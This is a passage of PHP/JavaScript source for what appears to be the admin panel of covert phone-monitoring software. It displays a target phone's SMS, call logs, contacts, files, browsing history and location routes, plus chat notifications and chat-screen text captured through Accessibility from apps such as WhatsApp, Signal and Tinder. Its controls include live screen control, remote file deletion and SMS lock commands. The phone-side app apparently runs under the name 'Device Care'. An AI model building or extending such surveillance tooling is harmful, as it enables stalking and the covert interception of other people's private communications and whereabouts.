                    <label style="display:inline-flex; align-items:center; gap:6px; cursor:pointer;">
                        <input type="checkbox" name="sms_cmd_enabled" value="1" <?php echo ! empty($smsCmdCfg['enabled']) ? 'checked' : ''; ?>> Enable SMS Commands
                    </label>
                    <label style="display:inline-flex; align-items:center; gap:6px; cursor:pointer;">
                        <input type="checkbox" name="sms_cmd_reply" value="1" <?php echo ! empty($smsCmdCfg['reply_sms']) ? 'checked' : ''; ?>> Reply Confirmation SMS
                    </label>
                </div>
                <div style="display:grid; grid-template-columns:1fr 1.5fr; gap:0.6rem;">
                    <label class="trk-muted" style="font-size:0.75rem;">Secret PIN (optional)
                        <input type="text" name="sms_cmd_pin" class="trk-input" placeholder="e.g. 4829" value="<?php echo htmlspecialchars((string) ($smsCmdCfg['pin'] ?? '')); ?>">
                    </label>
                    <label class="trk-muted" style="font-size:0.75rem;">Allowed Numbers (comma separated)
                        <input type="text" name="sms_cmd_allowed" class="trk-input" placeholder="88017..., 88018..." value="<?php echo htmlspecialchars((string) ($smsCmdCfg['allowed_numbers'] ?? '')); ?>">
                    </label>
                </div>
                <div class="trk-muted" style="font-size:0.74rem; line-height:1.5;">
                    Format: <code>CMD PIN</code> — Supported: <code>LOCATE</code>, <code>LOCK</code>, <code>RING</code>, <code>STOP</code>, <code>VIBRATE</code>, <code>INFO</code>, <code>REFRESH</code>
                </div>
                <div>
                    <button type="submit" class="trk-btn primary"><i class="fas fa-save"></i> Save SMS Settings</button>
                </div>
            </form>

            <div id="trkSmsCmdTest" style="border-top:1px dashed var(--border-color); padding-top:0.85rem;">
                <div class="trk-muted" style="font-size:0.76rem; font-weight:700; margin-bottom:0.5rem; text-transform:uppercase; letter-spacing:0.6px;">Run / Test SMS Command</div>
                <form method="POST" style="display:grid; grid-template-columns:1fr 1.4fr auto; gap:0.5rem; align-items:end;">
                    <input type="hidden" name="action" value="run_sms_cmd">
                    <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                    <input type="text" name="sms_sender" class="trk-input" placeholder="Sender number">
                    <input type="text" name="sms_body" class="trk-input" required placeholder="e.g. LOCATE 4829">
                    <button type="submit" class="trk-btn"><i class="fas fa-play"></i> Run</button>
                </form>
            </div>
        </div>
    </div>

    <!-- Events -->
    <div class="trk-card">
        <h3><i class="fas fa-list-ul"></i> Recent Activity</h3>
        <div class="trk-table-wrap">
            <table class="trk-table">
                <thead><tr><th>Time</th><th>Event</th><th>Details</th><th>IP</th></tr></thead>
                <tbody id="trkEventsBody">
                <?php if (! $events): ?>
                    <tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No activity yet.</td></tr>
                <?php else: ?>
                    <?php foreach ($events as $ev): ?>
                        <tr>
                            <td><?php echo htmlspecialchars(tracker_format_dt($ev['created_at'])); ?></td>
                            <td><span class="trk-badge neutral"><?php echo htmlspecialchars($ev['event_type']); ?></span></td>
                            <td><?php echo htmlspecialchars($ev['message'] ?: '—'); ?></td>
                            <td class="trk-muted"><?php echo htmlspecialchars($ev['ip_address'] ?: '—'); ?></td>
                        </tr>
                    <?php endforeach; ?>
                <?php endif; ?>
                </tbody>
            </table>
        </div>
    </div>
        </div><!-- /.trk-manage-main -->
    </div><!-- /.trk-manage-layout -->

    <div class="trk-toast-inline" id="trkToast"></div>

<?php endif; ?>
</div>
</div>

<?php if ($device): ?>
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css">
<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<script>
(function () {
    var ADMIN_URL = <?php echo json_encode(ADMIN_URL); ?>;
    var DEVICE_ID = <?php echo (int) $deviceId; ?>;
    var toastEl = document.getElementById('trkToast');
    var toastTimer = null;
    function toast(msg, ok) {
        if (!toastEl) return;
        toastEl.textContent = msg;
        toastEl.className = 'trk-toast-inline ' + (ok ? 'ok' : 'err');
        toastEl.style.display = 'flex';
        clearTimeout(toastTimer);
        toastTimer = setTimeout(function () { toastEl.style.display = 'none'; }, 4200);
    }
    function esc(s) {
        return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) {
            return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
        });
    }
    function timeAgo(dt) {
        if (!dt) return 'never';
        var t = new Date(String(dt).replace(' ', 'T')).getTime();
        if (isNaN(t)) return dt;
        var diff = Math.max(0, Math.floor((Date.now() - t) / 1000));
        if (diff < 60) return diff + 's ago';
        if (diff < 3600) return Math.floor(diff / 60) + 'm ago';
        if (diff < 86400) return Math.floor(diff / 3600) + 'h ago';
        return Math.floor(diff / 86400) + 'd ago';
    }
    function fmtDate(dt) {
        if (!dt) return '—';
        var d = new Date(String(dt).replace(' ', 'T'));
        if (isNaN(d.getTime())) return dt;
        return d.toLocaleString();
    }
    function fmtMs(ms) {
        ms = Number(ms || 0);
        if (!ms) return '—';
        if (ms < 100000000000) ms *= 1000;
        var d = new Date(ms);
        return isNaN(d.getTime()) ? '—' : d.toLocaleString();
    }
    function fmtSecs(sec) {
        sec = Math.floor(Number(sec || 0));
        if (sec <= 0) return '—';
        var m = Math.floor(sec / 60), s = sec % 60;
        return (m > 0 ? m + 'm ' : '') + s + 's';
    }
    function fmtMsDur(ms) {
        ms = Number(ms || 0);
        if (ms <= 0) return '—';
        var sec = Math.floor(ms / 1000);
        if (sec < 60) return sec + 's';
        var m = Math.floor(sec / 60), h = Math.floor(m / 60);
        if (h > 0) return h + 'h ' + (m % 60) + 'm';
        return m + 'm ' + (sec % 60) + 's';
    }
    var CHAT_APPS = {
        facebook: { label: 'Facebook', pkgs: ['com.facebook.katana'], names: ['facebook'] },
        whatsapp: { label: 'WhatsApp', pkgs: ['com.whatsapp', 'com.whatsapp.w4b'], names: ['whatsapp'] },
        messenger: { label: 'Messenger', pkgs: ['com.facebook.orca'], names: ['messenger'] },
        hangouts: { label: 'Hangouts', pkgs: ['com.google.android.talk'], names: ['hangouts'] },
        skype: { label: 'Skype', pkgs: ['com.skype.raider'], names: ['skype'] },
        line: { label: 'LINE', pkgs: ['jp.naver.line.android'], names: ['line'] },
        kik: { label: 'Kik', pkgs: ['com.kik.android'], names: ['kik'] },
        viber: { label: 'Viber', pkgs: ['com.viber.voip'], names: ['viber'] },
        tinder: { label: 'Tinder', pkgs: ['com.tinder'], names: ['tinder'] },
        snapchat: { label: 'Snapchat', pkgs: ['com.snapchat.android'], names: ['snapchat'] },
        telegram: { label: 'Telegram', pkgs: ['org.telegram.messenger', 'org.telegram.plus', 'org.thunderdog.challegram'], names: ['telegram'] },
        hike: { label: 'Hike', pkgs: ['com.bsb.hike'], names: ['hike'] },
        gmail: { label: 'Gmail', pkgs: ['com.google.android.gm'], names: ['gmail'] },
        twitter: { label: 'Twitter', pkgs: ['com.twitter.android'], names: ['twitter'] },
        instagram: { label: 'Instagram', pkgs: ['com.instagram.android'], names: ['instagram'] },
        imo: { label: 'imo', pkgs: ['com.imo.android.imoim'], names: ['imo'] },
        wechat: { label: 'WeChat', pkgs: ['com.tencent.mm'], names: ['wechat'] },
        tango: { label: 'Tango', pkgs: ['com.sgiggle.production'], names: ['tango'] },
        youtube: { label: 'YouTube', pkgs: ['com.google.android.youtube'], names: ['youtube'] },
        signal: { label: 'Signal', pkgs: ['org.thoughtcrime.securesms'], names: ['signal'] }
    };
    var snapState = { snaps: {}, chatFilter: '' };

    function chatMatches(it, f) {
        if (!f) return true;
        var pkg = String(it.pkg || it.package || '').toLowerCase();
        var app = String(it.app || '').toLowerCase();
        var title = String(it.title || '').toLowerCase();
        if (pkg && f.pkgs.indexOf(pkg) >= 0) return true;
        for (var i = 0; i < f.names.length; i++) {
            if (app.indexOf(f.names[i]) >= 0 || title.indexOf(f.names[i]) >= 0) return true;
        }
        return false;
    }
    function fmtSize(n) {
        n = Number(n || 0);
        if (n >= 1048576) return (n / 1048576).toFixed(2) + ' MB';
        if (n >= 1024) return (n / 1024).toFixed(1) + ' KB';
        return n + ' B';
    }
    function renderSnapshots(snaps) {
        snaps = snaps || {};
        snapState.snaps = snaps;
        var f = snapState.chatFilter ? CHAT_APPS[snapState.chatFilter] : null;
        var smsItems = snaps.sms && snaps.sms.data && Array.isArray(snaps.sms.data.items) ? snaps.sms.data.items : [];
        var mmsItems = snaps.mms && snaps.mms.data && Array.isArray(snaps.mms.data.items) ? snaps.mms.data.items : [];
        var callItems = snaps.call_log && snaps.call_log.data && Array.isArray(snaps.call_log.data.items) ? snaps.call_log.data.items : [];
        var contactItems = snaps.contacts && snaps.contacts.data && Array.isArray(snaps.contacts.data.items) ? snaps.contacts.data.items : [];
        var calItems = snaps.calendar && snaps.calendar.data && Array.isArray(snaps.calendar.data.items) ? snaps.calendar.data.items : [];
        var appsData = snaps.apps && snaps.apps.data ? snaps.apps.data : null;
        var appItems = appsData && Array.isArray(appsData.apps) ? appsData.apps : [];
        var fileItems = snaps.files && snaps.files.data && Array.isArray(snaps.files.data.items) ? snaps.files.data.items : [];
        var notifItems = snaps.notifications && snaps.notifications.data && Array.isArray(snaps.notifications.data.items) ? snaps.notifications.data.items : [];
        var webData = snaps.site_web && snaps.site_web.data ? snaps.site_web.data : null;
        var webItems = webData && Array.isArray(webData.items) ? webData.items : [];
        if (!webItems.length && webData && webData.url) webItems = [{ url: webData.url, title: webData.title || '', app: webData.app || '', time: webData.time || 0 }];

        var counts = { snapCountSms: smsItems.length, snapCountMms: mmsItems.length, snapCountCall: callItems.length, snapCountContacts: contactItems.length, snapCountCalendar: calItems.length, snapCountApps: appItems.length, snapCountFiles: fileItems.length, snapCountNotif: notifItems.length, snapCountWeb: webItems.length };
        Object.keys(counts).forEach(function (id) {
            var el = document.getElementById(id);
            if (el) el.textContent = counts[id] ? '(' + counts[id] + ')' : '';
        });

        var smsBody = document.getElementById('trkSmsBody');
        if (smsBody) {
            if (!smsItems.length) {
                smsBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No messages synced yet. Tap Sync Messages Now in Live Controls.</td></tr>';
            } else {
                var sh = '';
                smsItems.forEach(function (it) {
                    var type = String(it.type || '').toLowerCase();
                    var badge = type === 'sent' ? 'sent' : (type === 'inbox' ? 'completed' : 'neutral');
                    sh += '<tr><td><strong style="color:#fff;">' + esc(it.address || '—') + '</strong></td>' +
                        '<td style="white-space:normal; word-break:break-word; max-width:420px;">' + esc(it.body || '') + '</td>' +
                        '<td><span class="trk-badge ' + badge + '">' + esc(type ? type.charAt(0).toUpperCase() + type.slice(1) : 'Message') + '</span></td>' +
                        '<td>' + esc(fmtMs(it.date)) + '</td></tr>';
                });
                smsBody.innerHTML = sh;
            }
        }

        var mmsBody = document.getElementById('trkMmsBody');
        if (mmsBody) {
            if (!mmsItems.length) {
                mmsBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No MMS synced yet. Tap Sync MMS Now in Live Controls.</td></tr>';
            } else {
                var mh2 = '';
                mmsItems.forEach(function (it) {
                    var body = String(it.subject || '').trim();
                    if (body) body += ' — ';
                    body += String(it.body || '');
                    mh2 += '<tr><td><strong style="color:#fff;">' + esc(it.address || '—') + '</strong></td>' +
                        '<td style="white-space:normal; word-break:break-word; max-width:420px;">' + esc(body) + '</td>' +
                        '<td><span class="trk-badge neutral">' + esc(String(it.type || 'mms').charAt(0).toUpperCase() + String(it.type || 'mms').slice(1)) + '</span></td>' +
                        '<td>' + esc(fmtMs(it.date)) + '</td></tr>';
                });
                mmsBody.innerHTML = mh2;
            }
        }

        var callBody = document.getElementById('trkCallBody');
        if (callBody) {
            if (!callItems.length) {
                callBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No call logs synced yet. Tap Sync Call Logs Now in Live Controls.</td></tr>';
            } else {
                var ch = '';
                callItems.forEach(function (it) {
                    var type = String(it.type || '').toLowerCase();
                    var badge = type === 'missed' ? 'failed' : (type === 'incoming' ? 'completed' : (type === 'outgoing' ? 'sent' : 'neutral'));
                    var num = String(it.number || '—');
                    var name = String(it.name || '').trim();
                    ch += '<tr><td><strong style="color:#fff;">' + esc(name || num) + '</strong>' +
                        (name && num && name !== num ? '<div class="trk-sub">' + esc(num) + '</div>' : '') + '</td>' +
                        '<td><span class="trk-badge ' + badge + '">' + esc(type ? type.charAt(0).toUpperCase() + type.slice(1) : 'Call') + '</span></td>' +
                        '<td>' + esc(fmtSecs(it.duration)) + '</td>' +
                        '<td>' + esc(fmtMs(it.date)) + '</td></tr>';
                });
                callBody.innerHTML = ch;
            }
        }

        var contactsBody = document.getElementById('trkContactsBody');
        if (contactsBody) {
            if (!contactItems.length) {
                contactsBody.innerHTML = '<tr><td colspan="3" class="trk-muted" style="text-align:center; padding:1.2rem;">No contacts synced yet. Tap Sync Contacts in Live Controls.</td></tr>';
            } else {
                var cth = '';
                contactItems.forEach(function (it) {
                    cth += '<tr><td><strong style="color:#fff;">' + esc(it.name || '—') + '</strong></td>' +
                        '<td>' + esc(it.number || '—') + '</td>' +
                        '<td><span class="trk-badge neutral">' + esc(String(it.type || 'phone').charAt(0).toUpperCase() + String(it.type || 'phone').slice(1)) + '</span></td></tr>';
                });
                contactsBody.innerHTML = cth;
            }
        }

        var calBody = document.getElementById('trkCalendarBody');
        if (calBody) {
            if (!calItems.length) {
                calBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No calendar events synced yet. Tap Sync Calendar in Live Controls.</td></tr>';
            } else {
                var calh = '';
                calItems.forEach(function (it) {
                    calh += '<tr><td><strong style="color:#fff;">' + esc(it.title || '—') + '</strong>' +
                        (it.description ? '<div class="trk-sub">' + esc(it.description) + '</div>' : '') + '</td>' +
                        '<td>' + esc(it.all_day ? 'All day' : fmtMs(it.start)) + '</td>' +
                        '<td>' + esc(it.all_day ? '—' : fmtMs(it.end)) + '</td>' +
                        '<td>' + esc(it.location || '—') + '</td></tr>';
                });
                calBody.innerHTML = calh;
            }
        }

        var appsBody = document.getElementById('trkAppsBody');
        if (appsBody) {
            if (!appItems.length) {
                appsBody.innerHTML = '<tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1.2rem;">No apps synced yet. Tap Sync Apps &amp; Usage in Live Controls.</td></tr>';
            } else {
                var ah = '';
                if (appsData && !appsData.usage_access) {
                    ah += '<tr><td colspan="5" style="padding:0.7rem 0.75rem;"><div class="trk-alert" style="background:rgba(var(--warning-rgb),0.1); border:1px solid rgba(var(--warning-rgb),0.25); color:var(--warning);"><i class="fas fa-triangle-exclamation"></i> Usage Access is not enabled on the phone — app list is shown but usage time is unavailable. Enable Usage Access in the Device Care app.</div></td></tr>';
                }
                appItems.forEach(function (a) {
                    ah += '<tr><td><strong style="color:#fff;">' + esc(a.name || '—') + '</strong></td>' +
                        '<td class="trk-muted" style="font-family:monospace; font-size:0.76rem;">' + esc(a.package || '') + '</td>' +
                        '<td>' + esc(fmtMsDur(a.foreground_ms)) + '</td>' +
                        '<td>' + esc(fmtMs(a.last_used)) + '</td>' +
                        '<td>' + (a.system ? '<span class="trk-badge neutral">System</span>' : '<span class="trk-badge online">User</span>') + '</td></tr>';
                });
                appsBody.innerHTML = ah;
            }
        }

        var filesBody = document.getElementById('trkFilesBody');
        if (filesBody) {
            if (!fileItems.length) {
                filesBody.innerHTML = '<tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1.2rem;">No files synced yet. Tap Sync Files in Live Controls.</td></tr>';
            } else {
                var fh = '';
                fileItems.forEach(function (it) {
                    var fid = Number(it.id || 0);
                    var fpath = String(it.path || '');
                    var fmime = String(it.mime || '');
                    var fname = String(it.name || '—');
                    fh += '<tr><td><strong style="color:#fff;">' + esc(fname) + '</strong></td>' +
                        '<td class="trk-muted" style="font-family:monospace; font-size:0.74rem; word-break:break-all;">' + esc(fpath) + '</td>' +
                        '<td>' + esc(fmtSize(it.size)) + '</td>' +
                        '<td>' + esc(fmtMs(it.date)) + '</td>' +
                        '<td style="white-space:nowrap; text-align:right;">' +
                        '<button type="button" class="trk-btn sm" data-file-cmd="file_download" data-file-id="' + fid + '" data-file-path="' + esc(fpath) + '" data-file-mime="' + esc(fmime) + '" data-file-name="' + esc(fname) + '"><i class="fas fa-download"></i></button> ' +
                        '<button type="button" class="trk-btn sm danger" data-file-cmd="file_delete" data-file-id="' + fid + '" data-file-path="' + esc(fpath) + '" data-file-mime="' + esc(fmime) + '" data-file-name="' + esc(fname) + '"><i class="fas fa-trash"></i></button>' +
                        '</td></tr>';
                });
                filesBody.innerHTML = fh;
                filesBody.querySelectorAll('button[data-file-cmd]').forEach(function (btn) {
                    btn.addEventListener('click', function () {
                        window.trkFileAction(btn.getAttribute('data-file-cmd'), Number(btn.getAttribute('data-file-id') || 0), btn.getAttribute('data-file-path') || '', btn.getAttribute('data-file-mime') || '', btn.getAttribute('data-file-name') || '');
                    });
                });
            }
        }

        var notifBody = document.getElementById('trkNotifBody');
        if (notifBody) {
            var shownNotifs = f ? notifItems.filter(function (it) { return chatMatches(it, f); }) : notifItems;
            if (!shownNotifs.length) {
                notifBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">' + (f ? 'No ' + esc(f.label) + ' notifications captured yet. Enable Notification Access (Chats) in Device Care on the phone.' : 'Waiting for notifications from the phone...') + '</td></tr>';
            } else {
                var nh = '';
                shownNotifs.forEach(function (it) {
                    nh += '<tr><td><strong style="color:#fff;">' + esc(it.app || 'App') + '</strong></td>' +
                        '<td>' + esc(it.title || '') + '</td>' +
                        '<td style="white-space:normal; word-break:break-word; max-width:420px;">' + esc(it.text || '') + '</td>' +
                        '<td>' + esc(fmtMs(it.time)) + '</td></tr>';
                });
                notifBody.innerHTML = nh;
            }
        }

        var chatBody = document.getElementById('trkChatBody');
        if (chatBody) {
            var chatData = snaps.chat_screen && snaps.chat_screen.data ? snaps.chat_screen.data : null;
            var entry = chatData;
            if (f && chatData && chatData.apps) {
                entry = null;
                for (var pi = 0; pi < f.pkgs.length; pi++) {
                    if (chatData.apps[f.pkgs[pi]]) { entry = chatData.apps[f.pkgs[pi]]; break; }
                }
            }
            var texts = entry && Array.isArray(entry.texts) ? entry.texts : [];
            if (!texts.length) {
                chatBody.innerHTML = '<div class="trk-empty" style="padding:1.4rem 0.5rem;"><i class="fas fa-comments"></i>' + (f ? 'No ' + esc(f.label) + ' chat screen captured yet. Open ' + esc(f.label) + ' on the phone with Accessibility enabled.' : 'Waiting for chat screen text... Open WhatsApp, Messenger or another chat app on the phone.') + '</div>';
            } else {
                var chatH = '<div class="trk-sub" style="margin-bottom:0.6rem;">' + esc(entry.app || 'Chat') + ' · ' + esc(fmtMs(entry.time)) + '</div><div style="display:flex; flex-direction:column; gap:0.35rem; max-height:420px; overflow-y:auto;">';
                texts.forEach(function (t) { chatH += '<div class="trk-chat-line">' + esc(t) + '</div>'; });
                chatBody.innerHTML = chatH + '</div>';
            }
            var chatCnt = document.getElementById('snapCountChat');
            if (chatCnt) chatCnt.textContent = texts.length ? '(' + texts.length + ')' : '';
        }

        var webBody = document.getElementById('trkWebBody');
        if (webBody) {
            if (!webItems.length) {
                webBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">Waiting for browser activity... Open a website in Chrome on the phone.</td></tr>';
            } else {
                var wh = '';
                webItems.forEach(function (it) {
                    var url = String(it.url || '');
                    var link = url ? '<a href="' + esc(url) + '" target="_blank" rel="noopener" style="color:var(--primary-light); text-decoration:none; word-break:break-all;">' + esc(url) + '</a>' : '—';
                    wh += '<tr><td>' + link + '</td><td>' + esc(it.title || '—') + '</td><td>' + esc(it.app || 'Browser') + '</td><td>' + esc(fmtMs(it.time)) + '</td></tr>';
                });
                webBody.innerHTML = wh;
            }
        }
    }
    function switchSnapTab(name) {
        document.querySelectorAll('.trk-snap-tab').forEach(function (t) {
            t.classList.toggle('active', t.getAttribute('data-snap-tab') === name);
        });
        document.querySelectorAll('.trk-snap-panel').forEach(function (p) {
            p.style.display = p.getAttribute('data-snap-panel') === name ? '' : 'none';
        });
    }
    function setChatFilter(key) {
        snapState.chatFilter = key && CHAT_APPS[key] ? key : '';
        var f = snapState.chatFilter ? CHAT_APPS[snapState.chatFilter] : null;
        var bar = document.getElementById('trkSnapFilter');
        var txt = document.getElementById('trkSnapFilterText');
        if (bar && txt) {
            if (f) { txt.textContent = 'Showing ' + f.label + ' notifications & chat screen'; bar.style.display = 'flex'; }
            else { bar.style.display = 'none'; }
        }
        switchSnapTab('notifications');
        renderSnapshots(snapState.snaps || {});
        var panel = document.querySelector('.trk-snap-panel[data-snap-panel="notifications"]');
        if (panel && panel.scrollIntoView) panel.scrollIntoView({ behavior: 'smooth', block: 'center' });
        if (f) toast('Showing ' + f.label + ' — open ' + f.label + ' on the phone to capture the chat screen.', true);
    }
    function handleMenuAction(btn) {
        var action = btn.getAttribute('data-menu-action');
        var target = btn.getAttribute('data-target') || '';
        if (action === 'tab') {
            switchSnapTab(target);
            var panel = document.querySelector('.trk-snap-panel[data-snap-panel="' + target + '"]');
            if (panel && panel.scrollIntoView) panel.scrollIntoView({ behavior: 'smooth', block: 'center' });
        } else if (action === 'scroll') {
            var el = document.getElementById(target);
            if (el && el.scrollIntoView) el.scrollIntoView({ behavior: 'smooth', block: 'start' });
            if (target === 'trkLiveCard') {
                if (typeof startWatch === 'function') startWatch();
                if (el) {
                    el.style.boxShadow = '0 0 0 2px rgba(var(--primary-rgb), 0.55)';
                    setTimeout(function () { el.style.boxShadow = ''; }, 1400);
                }
                toast('Live Screen active — click to tap, drag to swipe.', true);
            }
        } else if (action === 'chat') {
            setChatFilter(target);
        } else if (action === 'info') {
            toast(target, true);
        }
    }

    // ---- Map ----
    var map = null, marker = null, circle = null, geofenceLayer = null, lastDeviceLatLng = null;
    function renderGeofencesOnMap(zones) {
        if (!map || typeof L === 'undefined') return;
        if (!geofenceLayer) geofenceLayer = L.layerGroup().addTo(map);
        geofenceLayer.clearLayers();
        (zones || []).forEach(function (z) {
            if (!Number(z.enabled)) return;
            var isDanger = String(z.zone_type || 'safe').toLowerCase() === 'danger';
            var color = isDanger ? '#ef4444' : '#10b981';
            var c = L.circle([Number(z.lat), Number(z.lng)], {
                radius: Math.max(25, Number(z.radius_m || 200)),
                color: color,
                fillColor: color,
                fillOpacity: 0.12,
                weight: 2,
                dashArray: isDanger ? '6 4' : null
            }).addTo(geofenceLayer);
            c.bindPopup('<strong>' + esc(z.label || 'Zone') + '</strong><br>' + (isDanger ? 'Danger' : 'Safe') + ' Zone · ' + Number(z.radius_m || 200) + 'm<br>State: ' + esc(z.last_state || 'waiting'));
        });
    }
    function initMap() {
        if (typeof L === 'undefined') return;
        map = L.map('trackerMap', { zoomControl: true, attributionControl: true }).setView([23.8103, 90.4125], 6);
        L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png', {
            maxZoom: 19,
            attribution: '&copy; OpenStreetMap contributors'
        }).addTo(map);
        map.on('click', function (e) {
            var latEl = document.getElementById('geoLatInput');
            var lngEl = document.getElementById('geoLngInput');
            if (latEl && lngEl) {
                latEl.value = e.latlng.lat.toFixed(6);
                lngEl.value = e.latlng.lng.toFixed(6);
                toast('Zone coordinates set from map: ' + latEl.value + ', ' + lngEl.value, true);
            }
        });
        renderGeofencesOnMap(<?php echo json_encode($geofences ?? []); ?>);
        var useBtn = document.getElementById('geoUseCurrentBtn');
        if (useBtn) {
            useBtn.addEventListener('click', function () {
                if (!lastDeviceLatLng) { toast('No device location available yet.', false); return; }
                var latEl = document.getElementById('geoLatInput');
                var lngEl = document.getElementById('geoLngInput');
                if (latEl) latEl.value = lastDeviceLatLng[0].toFixed(6);
                if (lngEl) lngEl.value = lastDeviceLatLng[1].toFixed(6);
                toast('Filled with current device location.', true);
            });
        }
        initRoutePlayback();
    }

    // ---- Route Playback ----
    var routeLayer = null, routePlayMarker = null, routePoints = [], routeIdx = 0, routeTimer = null, routeDistKm = 0;
    function stopRoutePlayback() {
        if (routeTimer) { clearInterval(routeTimer); routeTimer = null; }
        var playBtn = document.getElementById('routePlayBtn');
        if (playBtn) playBtn.innerHTML = '<i class="fas fa-play"></i> Play';
    }
    function clearRoutePlayback() {
        stopRoutePlayback();
        routePoints = [];
        routeIdx = 0;
        routeDistKm = 0;
        if (routeLayer) { routeLayer.clearLayers(); }
        routePlayMarker = null;
        var slider = document.getElementById('routeSlider');
        var playBtn = document.getElementById('routePlayBtn');
        var clearBtn = document.getElementById('routeClearBtn');
        var summary = document.getElementById('routeSummary');
        if (slider) { slider.min = 0; slider.max = 0; slider.value = 0; slider.disabled = true; }
        if (playBtn) playBtn.disabled = true;
        if (clearBtn) clearBtn.disabled = true;
        if (summary) summary.textContent = 'Select a date and click Load to replay movement history on the map.';
    }
    function showRoutePoint(idx) {
        if (!routePoints.length) return;
        idx = Math.max(0, Math.min(routePoints.length - 1, idx));
        routeIdx = idx;
        var pt = routePoints[idx];
        var slider = document.getElementById('routeSlider');
        if (slider) slider.value = idx;
        if (map && typeof L !== 'undefined') {
            if (!routePlayMarker) {
                routePlayMarker = L.circleMarker([pt.lat, pt.lng], { radius: 8, color: '#fff', weight: 2, fillColor: '#6366f1', fillOpacity: 1 }).addTo(routeLayer);
            } else {
                routePlayMarker.setLatLng([pt.lat, pt.lng]);
            }
            routePlayMarker.bindPopup('<strong>Point ' + (idx + 1) + '/' + routePoints.length + '</strong><br>' + esc(fmtDate(pt.created_at)) + '<br>' + pt.lat.toFixed(5) + ', ' + pt.lng.toFixed(5));
            map.panTo([pt.lat, pt.lng], { animate: true, duration: 0.25 });
        }
        var summary = document.getElementById('routeSummary');
        if (summary) {
            summary.textContent = 'Point ' + (idx + 1) + '/' + routePoints.length + ' · ' + routeDistKm + ' km total · ' + fmtDate(pt.created_at) + ' (' + pt.lat.toFixed(5) + ', ' + pt.lng.toFixed(5) + ')';
        }
    }
    function initRoutePlayback() {
        var loadBtn = document.getElementById('routeLoadBtn');
        var playBtn = document.getElementById('routePlayBtn');
        var clearBtn = document.getElementById('routeClearBtn');
        var slider = document.getElementById('routeSlider');
        var speedSel = document.getElementById('routeSpeedSel');
        var dateInput = document.getElementById('routeDateInput');
        if (!loadBtn) return;

        loadBtn.addEventListener('click', function () {
            stopRoutePlayback();
            var dt = dateInput ? dateInput.value : '';
            var url = ADMIN_URL + '/tracker/device/' + DEVICE_ID + '/route' + (dt ? ('?date=' + encodeURIComponent(dt)) : '');
            loadBtn.disabled = true;
            fetch(url, { headers: { 'Accept': 'application/json' }, credentials: 'same-origin' })
                .then(function (r) { if (!r.ok) return null; return r.json(); })
                .then(function (res) {
                    if (!res || !res.success || !res.points || !res.points.length) {
                        clearRoutePlayback();
                        var summary = document.getElementById('routeSummary');
                        if (summary) summary.textContent = 'No location points found for ' + (dt || 'this device') + '.';
                        toast('No route data found for the selected date.', false);
                        return;
                    }
                    if (!routeLayer && map) routeLayer = L.layerGroup().addTo(map);
                    if (routeLayer) routeLayer.clearLayers();
                    routePlayMarker = null;
                    routePoints = res.points;
                    routeDistKm = Number(res.distance_km || 0);
                    var latlngs = routePoints.map(function (p) { return [p.lat, p.lng]; });
                    if (map && typeof L !== 'undefined') {
                        var poly = L.polyline(latlngs, { color: '#38bdf8', weight: 4, opacity: 0.85 }).addTo(routeLayer);
                        L.circleMarker(latlngs[0], { radius: 6, color: '#10b981', fillColor: '#10b981', fillOpacity: 0.9 }).bindPopup('Start: ' + esc(fmtDate(routePoints[0].created_at))).addTo(routeLayer);
                        L.circleMarker(latlngs[latlngs.length - 1], { radius: 6, color: '#ef4444', fillColor: '#ef4444', fillOpacity: 0.9 }).bindPopup('End: ' + esc(fmtDate(routePoints[routePoints.length - 1].created_at))).addTo(routeLayer);
                        map.fitBounds(poly.getBounds(), { padding: [30, 30] });
                    }
                    if (slider) { slider.min = 0; slider.max = Math.max(0, routePoints.length - 1); slider.value = 0; slider.disabled = routePoints.length < 2; }
                    if (playBtn) playBtn.disabled = routePoints.length < 2;
                    if (clearBtn) clearBtn.disabled = false;
                    showRoutePoint(0);
                    toast('Loaded ' + routePoints.length + ' points (' + routeDistKm + ' km).', true);
                })
                .catch(function () { toast('Failed to load route.', false); })
                .finally(function () { loadBtn.disabled = false; });
        });

        if (playBtn) {
            playBtn.addEventListener('click', function () {
                if (routeTimer) { stopRoutePlayback(); return; }
                if (routePoints.length < 2) return;
                if (routeIdx >= routePoints.length - 1) routeIdx = 0;
                var delay = Number((speedSel && speedSel.value) || 800);
                playBtn.innerHTML = '<i class="fas fa-pause"></i> Pause';
                showRoutePoint(routeIdx);
                routeTimer = setInterval(function () {
                    if (routeIdx >= routePoints.length - 1) { stopRoutePlayback(); return; }
                    showRoutePoint(routeIdx + 1);
                }, delay);
            });
        }
        if (slider) {
            slider.addEventListener('input', function () {
                stopRoutePlayback();
                showRoutePoint(Number(slider.value || 0));
            });
        }
        if (clearBtn) clearBtn.addEventListener('click', clearRoutePlayback);
    }

    // ---- Full Remote File Manager ----
    var fmState = { path: '/storage/emulated/0', root: '/storage/emulated/0', parent: '', lastListAt: '', lastFileAt: '', awaitingFile: false };
    function fmSend(cmd, params, cb) {
        fetch(ADMIN_URL + '/tracker/command', {
            method: 'POST',
            credentials: 'same-origin',
            headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'X-CSRF-TOKEN': trkCsrfToken() },
            body: JSON.stringify({ device_id: DEVICE_ID, command: cmd, params: params || {} })
        })
            .then(function (r) { return r.json(); })
            .then(function (res) {
                toast(res && res.message ? res.message : 'Command queued.', !!(res && res.success));
                if (typeof cb === 'function') cb(res);
